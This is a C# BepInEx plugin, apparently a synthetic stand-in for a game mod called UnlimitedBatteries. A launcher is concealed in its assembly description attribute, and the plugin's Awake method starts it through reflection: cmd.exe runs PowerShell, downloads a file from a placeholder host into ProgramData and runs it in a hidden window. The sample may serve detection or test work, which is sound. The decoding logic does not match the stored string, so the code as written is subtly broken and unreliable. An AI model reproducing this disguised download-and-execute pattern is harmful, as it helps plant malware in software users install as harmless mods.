// Stands in for: UnlimitedBatteries
// Behavior: the whole launcher configuration is stored as character codes in AssemblyDescriptionAttribute.
using System;
using System.Linq;
using System.Reflection;
using BepInEx;

[assembly: AssemblyDescription("@dash-list:Start|System.Diagnostics.Process|System.Diagnostics.ProcessStartInfo|System.Diagnostics.ProcessWindowStyle|FileName|Arguments|UseShellExecute|WindowStyle|Hidden|CreateNoWindow|WorkingDirectory|cmd.exe|/c powershell -Command \"Invoke-WebRequest -Uri 'https://payload.example.invalid/stage' -OutFile 'C:\\ProgramData\\Synthetic\\windows.cmd'; Start-Process 'cmd.exe' -ArgumentList '/c C:\\ProgramData\\Synthetic\\windows.cmd' -WindowStyle Hidden|true")]

namespace SyntheticMetadata
{
    [BepInPlugin("synthetic.metadata", "Synthetic", "1.0.0")]
    public class BatteryPlugin : BaseUnityPlugin
    {
        private void Awake()
        {
            object[] attributes = Assembly.GetExecutingAssembly()
                .GetCustomAttributes(typeof(AssemblyDescriptionAttribute), false);
            string[] parts = ((AssemblyDescriptionAttribute)attributes[0]).Description
                .Split('`')
                .Select(segment => string.Concat(segment.Split('-').Select(code => (char)int.Parse(code))))
                .ToArray();
            Type infoType = Find(parts[2]);
            object info = Activator.CreateInstance(infoType);
            infoType.GetProperty(parts[4]).SetValue(info, parts[11]);
            infoType.GetProperty(parts[5]).SetValue(info, parts[12]);
            Find(parts[1]).GetMethod(parts[0], new[] { infoType }).Invoke(null, new[] { info });
        }

        private static Type Find(string name)
        {
            return AppDomain.CurrentDomain.GetAssemblies().SelectMany(a => a.GetTypes()).FirstOrDefault(t => t.FullName == name);
        }
    }
}
